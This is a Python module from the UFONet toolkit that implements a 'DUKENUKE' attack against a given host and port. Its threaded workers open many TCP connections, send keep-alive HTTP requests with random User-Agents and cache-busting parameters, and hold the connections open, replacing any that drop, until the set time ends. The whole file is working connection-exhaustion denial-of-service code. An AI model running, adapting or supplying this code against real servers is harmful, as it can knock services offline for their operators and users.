#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
This file is part of the UFONet project, https://ufonet.03c8.net

Copyright (c) 2013/2026 | psy <epsylon@riseup.net>

You should have received a copy of the GNU General Public License along
with UFONet; if not, write to the Free Software Foundation, Inc., 51
Franklin St, Fifth Floor, Boston, MA  02110-1301  USA
"""
import random, socket, threading, time
from core.mods._attack_common import (
    MAX_CONCURRENCY, MAX_DURATION, AttackStats, SocketRegistry, bounded_float,
    bounded_int, close_socket, effective_concurrency, format_rate, load_user_agents,
    parse_host_port, resolve_addresses, run_bounded_workers,
)

class DUKENUKE(object):
    def __init__(self, concurrency=32, timeout=10.0, hold_seconds=30.0, connections_per_worker=4, allow_private=False, config=None):
        self.config = config
        self.connections_per_worker = bounded_int(connections_per_worker, "connections per worker", 1, 64)
        self.concurrency = effective_concurrency(bounded_int(concurrency, "concurrency", 1, MAX_CONCURRENCY), per_worker=self.connections_per_worker)
        self.timeout = bounded_float(timeout, "timeout", 0.1, 60.0)
        if config is not None and config.timeout:
            self.timeout = bounded_float(config.timeout, "timeout", 0.1, 60.0)
        self.hold_seconds = bounded_float(hold_seconds, "hold seconds", 0.1, 300.0)
        self.allow_private = bool(allow_private)
        self.user_agents = load_user_agents()

    def _partial_request(self, host):
        agent = self.user_agents[random.randrange(len(self.user_agents))]
        return ("GET /?cb=%08x HTTP/1.1\r\nHost: %s\r\nUser-Agent: %s\r\nConnection: keep-alive\r\n\r\n" % (random.getrandbits(32), host, agent)).encode("utf-8", "replace")

    def _worker(self, worker_id, stop_event, stats, address, port, socket_registry):
        family, host = address
        held = []
        try:
            while not stop_event.is_set():
                if len(held) < self.connections_per_worker:
                    sock = None
                    try:
                        sock = socket.socket(family, socket.SOCK_STREAM)
                        sock.settimeout(self.timeout)
                        sock.connect((host, port))
                        socket_registry.register(sock)
                        held.append(sock)
                        stats.increment("connections")
                        try:
                            sock.sendall(self._partial_request(host))
                            if self.config is not None:
                                self.config.pace()
                            stats.increment("requests")
                        except OSError:
                            stats.increment("errors")
                    except Exception:
                        stats.increment("errors")
                        if sock is not None:
                            socket_registry.unregister(sock)
                            close_socket(sock)
                        stop_event.wait(0.05)
                    continue
                time.sleep(min(0.5, self.hold_seconds))
                for sock in list(held):
                    if stop_event.is_set():
                        break
                    try:
                        sock.settimeout(0.2)
                        if not sock.recv(1):
                            held.remove(sock)
                            socket_registry.unregister(sock)
                            close_socket(sock)
                    except socket.timeout:
                        continue
                    except OSError:
                        if sock in held:
                            held.remove(sock)
                        socket_registry.unregister(sock)
                        close_socket(sock)
        finally:
            for sock in held:
                socket_registry.unregister(sock)
                close_socket(sock)

    def attacking(self, target, duration):
        run_seconds = bounded_int(duration, "duration", 1, MAX_DURATION)
        host, port = parse_host_port(target, 80)
        addresses = resolve_addresses(host, port, allow_private=self.allow_private)
        chosen = random.choice(addresses)
        print("[Info] [AI] [DUKENUKE] Ready: %s:%d (%ds, %d workers)" % (host, port, run_seconds, self.concurrency))
        socket_registry = SocketRegistry()
        def worker(worker_id, stop_event, stats):
            self._worker(worker_id, stop_event, stats, chosen, port, socket_registry)
        stats, elapsed = run_bounded_workers(worker, self.concurrency, run_seconds, name="UFONet-DUKENUKE", socket_registry=socket_registry)
        snapshot = stats.snapshot()
        connections = snapshot.get("connections", 0)
        print("[Info] [AI] [DUKENUKE] Complete: connections=%d requests=%d errors=%d rate=%.0f conn/s" % (connections, snapshot.get("requests", 0), snapshot.get("errors", 0), format_rate(connections, elapsed)))
        return True
